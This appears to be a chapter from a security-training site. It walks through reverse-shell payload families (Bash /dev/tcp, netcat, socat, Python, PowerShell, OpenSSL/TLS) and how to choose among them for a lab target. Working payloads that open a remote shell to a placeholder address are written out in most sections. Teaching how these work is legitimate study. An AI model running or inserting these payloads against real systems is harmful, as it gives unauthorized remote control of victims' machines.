# Payload families: Bash, netcat, socat, Python and PowerShell

The same callback can be expressed through many runtimes. The right choice depends on what exists on the target, which shell will execute the command, how the input is quoted and whether the transport must be TCP, UDP or TLS.

> All examples use documentation addresses and are for isolated, authorized labs. This site does not execute them. Never run a payload against a system you do not own or have written permission to test.

## The contract every payload must satisfy

A reverse shell payload must:

1. create a transport connection to the listener;
2. attach the shell’s stdin, stdout and stderr to it;
3. execute a shell that stays alive;
4. survive the quoting and environment of the execution context.

If any step fails, the symptom is different:

| Failure | Symptom |
|---|---|
| No connection | Listener sees nothing |
| Connection, no output | stdout not attached |
| Connection, shell exits | stdin EOF or shell startup failure |
| Output, no input | stdin not attached or wrong descriptor |
| Garbled terminal | No PTY or wrong TERM |

## Bash and `/dev/tcp`

Bash has a built-in pseudo-device for TCP:

```bash
bash -i >& /dev/tcp/198.51.100.20/4443 0>&1
```

- `bash -i` starts an interactive shell.
- `>&` redirects stdout and stderr.
- `0>&1` makes stdin copy stdout, which is the socket.

`/dev/tcp` is a Bash feature, not POSIX `sh`. On Debian/Ubuntu, `/bin/sh` is often `dash`, which does not support it. If the execution context uses `sh`, use a different family or invoke `bash` explicitly.

UDP is possible with `/dev/udp`, but UDP has no connection semantics, no ordering and no retransmission. It is rarely a good interactive transport.

IPv6 needs no brackets in Bash — the address is split from the port at the first `/`:

```bash
bash -i >& /dev/tcp/2001:db8::20/4443 0>&1
```

Note the IPv6 port separator ambiguity: only the first `/` counts, so keep the address clean and test the exact string in a lab before relying on it.

## Netcat

Netcat has several incompatible implementations:

| Variant | Common flags | Notes |
|---|---|---|
| OpenBSD netcat | `nc -lvn 4443` | No `-e`; use a FIFO or `-c` where supported |
| Traditional netcat | `nc -lvnp 4443 -e /bin/bash` | `-e` executes a program; often blocked or absent |
| Ncat (Nmap) | `ncat -lvnp 4443 --sh-exec /bin/bash` | TLS, brokering, access control |
| BusyBox nc | `nc -lp 4443 -e /bin/sh` | Small feature set; `-e` support varies |
| Windows netcat | `nc.exe -lvp 4443 -e cmd.exe` | Separate binary; often quarantined |

A target-side bind example (conceptual):

```text
nc -lvnp 4444 -e /bin/bash
```

A target-side reverse example (conceptual):

```text
nc 198.51.100.20 4443 -e /bin/bash
```

Many modern builds omit `-e` for safety. A FIFO workaround exists, but it is fragile and easy to detect. In a lab, prefer a payload family that matches the available binary rather than assuming `-e` works.

## Socat

Socat is a relay tool with explicit addressing:

```text
socat TCP:198.51.100.20:4443 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
```

Useful options:

| Option | Effect |
|---|---|
| `pty` | Allocate a PTY for the child |
| `stderr` | Include stderr in the stream |
| `setsid` | New session; better job control |
| `sigint` | Pass Ctrl-C as SIGINT |
| `sane` | Restore terminal settings |
| `reuseaddr` | Reuse a listener address |
| `fork` | Handle multiple connections (listener side) |

Socat is powerful but not universally installed. Its explicit address syntax makes it easier to reason about than netcat variants.

## Python

A minimal Python 3 reverse shell:

```python
import socket, subprocess, os
s = socket.socket()
s.connect(("198.51.100.20", 4443))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
subprocess.call(["/bin/sh", "-i"])
```

Advantages:

- available on many Linux systems;
- explicit socket and descriptor handling;
- easy to add a PTY with `pty.spawn`.

Disadvantages:

- Python may not be installed on a minimal target;
- a Python 2 vs 3 mismatch changes syntax;
- the process tree and command line are visible.

A PTY variant:

```python
import pty, os
os.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)
pty.spawn("/bin/bash")
```

## Perl, Ruby, PHP and Node

These are common on web servers but not guaranteed:

| Runtime | Strength | Weakness |
|---|---|---|
| Perl | Often present on older Unix | Syntax noise, modules may be missing |
| Ruby | Readable socket API | Not installed by default on many servers |
| PHP | Often present in web stacks | `exec`/`system` may be disabled |
| Node.js | Common in modern web apps | Event-loop and quoting complexity |
| Java | Common in enterprise apps | Verbose; runtime version differences |
| Go/Rust | Static binaries | Need to deliver a compiled artifact |

The payload family should match the runtime that is actually available in the execution context, not the one that is convenient on the operator’s machine.

## PowerShell

A PowerShell reverse shell typically creates a `TcpClient`, gets its stream, and starts a process with redirected standard streams:

```powershell
$c = New-Object Net.Sockets.TcpClient('198.51.100.20',4443)
$s = $c.GetStream()
$b = New-Object byte[] 65536
while (($r = $s.Read($b,0,$b.Length)) -gt 0) {
  $cmd = [Text.Encoding]::ASCII.GetString($b,0,$r)
  $out = iex $cmd 2>&1 | Out-String
  $w = [Text.Encoding]::ASCII.GetBytes($out)
  $s.Write($w,0,$w.Length); $s.Flush()
}
```

PowerShell has several quoting layers:

- PowerShell single and double quotes;
- the command line passed to `powershell.exe`;
- `cmd.exe` if the parent is a batch context;
- the web framework or scheduler that launched it.

`-EncodedCommand` expects base64 of UTF-16LE bytes. It solves transport, not syntax. A UTF-8 base64 string usually fails.

`-NoProfile`, `-NonInteractive` and `-ExecutionPolicy Bypass` change behavior. Execution policy is not a security boundary; it is a configuration control.

## OpenSSL and TLS transports

A TLS-wrapped listener can protect the session in transit:

```text
openssl s_client -quiet -connect 198.51.100.20:4443
```

or a socat listener:

```text
socat OPENSSL-LISTEN:4443,cert=lab.crt,key=lab.key,verify=0 -
```

Caveats:

- the payload must speak TLS;
- `verify=0` provides encryption but not authentication;
- certificate verification needs a trust anchor on the target;
- TLS does not hide the connection metadata from the network.

Do not describe a TLS-wrapped shell as “secure” unless the certificate is verified and the authorization model is sound.

## Transport table

| Transport | Pros | Cons |
|---|---|---|
| TCP | Reliable, ordered, common | Egress policy may block unusual ports |
| UDP | Low overhead | No ordering, no retransmission, poor for interactive shells |
| TLS | Encrypted, blends with HTTPS | Certificate and payload complexity |
| SSH | Authenticated, encrypted, mature | Requires sshd/client and credentials |
| HTTP(S) | Often allowed through proxies | Request/response model; needs polling or tunneling |
| DNS | Often allowed | Slow, noisy, unreliable for interactive use |

A reverse shell does not require a raw TCP socket. It requires a bidirectional byte stream. Frameworks may use HTTP polling, WebSockets or DNS, but the same detection and authorization questions apply.

## Quoting and environment

Before choosing a payload, answer:

- Which shell will execute it?
- Is `bash` present, or only `sh`?
- Is the tool installed (`nc`, `socat`, `python3`, `perl`, `php`)?
- Is the path in `PATH`?
- Does the service account have a home directory and a shell?
- Are quotes, spaces, `$`, `&`, `|` or newlines consumed by an earlier parser?
- Is the target IPv4-only or IPv6-only?
- Is there a proxy that requires a CONNECT method?

A payload that works in an interactive shell can fail under a service account with a different `PATH`, `SHELL` or working directory.

## Choosing for a lab

| Target | Good first choice |
|---|---|
| Linux with Bash | Bash `/dev/tcp` or Python |
| Linux with netcat | Netcat, matching the variant |
| Minimal Linux | Socat or a static binary |
| Windows with PowerShell | PowerShell `TcpClient` |
| Web application | The runtime already present (PHP, Node, Python, Java) |
| Restricted egress | Test the allowed port and protocol first |

Always test the listener and the path before the payload. The [listener chapter](#/learn/revshell-03-listeners) covers the other half.

## Simulate it

- [Reverse callback](#/sim/revshell-reverse-callback)
- [Listeners — matching the payload](#/sim/revshell-listener)
- [Encoding — quoting and transport](#/sim/revshell-encoding)

## References and further reading

- [GNU Bash — redirections and `/dev/tcp`](https://www.gnu.org/software/bash/manual/html_node/Redirections.html)
- [OpenBSD netcat manual](https://man.openbsd.org/nc)
- [Ncat — Nmap reference guide](https://nmap.org/book/ncat-man.html)
- [socat manual](https://www.dest-unreach.org/socat/doc/socat.html)
- [Python socket documentation](https://docs.python.org/3/library/socket.html)
- [PowerShell — about_Redirection](https://learn.microsoft.com/powershell/module/microsoft.powershell.core/about/about_redirection)
- [PowerShell — about_PowerShell_exe](https://learn.microsoft.com/powershell/module/microsoft.powershell.core/about/about_powershell_exe)
- [RFC 9293 — TCP](https://www.rfc-editor.org/rfc/rfc9293)
- [RFC 768 — UDP](https://www.rfc-editor.org/rfc/rfc768)

Next: [Listeners: nc, ncat, socat, rlwrap and TLS](#/learn/revshell-03-listeners).
